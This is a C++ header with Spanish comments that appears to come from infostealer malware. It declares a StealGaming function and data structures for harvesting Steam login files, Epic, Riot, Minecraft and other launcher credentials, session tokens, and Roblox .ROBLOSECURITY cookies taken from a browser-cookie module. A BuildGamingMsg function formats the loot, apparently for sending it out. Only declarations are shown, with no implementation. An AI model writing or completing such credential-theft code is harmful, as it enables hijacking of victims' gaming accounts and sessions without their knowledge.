#pragma once
#include <string>
#include <vector>
#include <cstdint>
#include "browser.h"  // solo por BrowserOut (cookies -> Roblox)

struct GamingFile {
    std::string rel;                 // "Gaming/Steam/loginusers.vdf" (package normaliza)
    std::vector<uint8_t> data;
};

struct GamingOut {
    bool found = false;
    long nsteam = 0;                 // ficheros Steam
    long nepic = 0;
    long nriot = 0;
    long nmc = 0;                    // Minecraft (vanilla + launchers)
    long nother = 0;                 // Ubisoft/GOG/Battle.net/EA/Rockstar
    long nroblox = 0;                // cookies .ROBLOSECURITY
    long nfiles = 0;
    std::vector<std::string> accounts;  // preview (Steam AccountName, MC profiles...)
    std::string roblox;              // lineas "[tag] cookie=..." (package -> Roblox.txt)
    std::string sessions;            // lineas con ssid/token/session de yamls/vdf (package -> Sessions.txt)
    std::vector<GamingFile> files;
    std::string summary;
};

// brow puede ser nullptr (sin Roblox); si se pasa, extrae .ROBLOSECURITY de sus cookies
GamingOut StealGaming(const BrowserOut* brow = nullptr);
std::string BuildGamingMsg(const GamingOut& g);
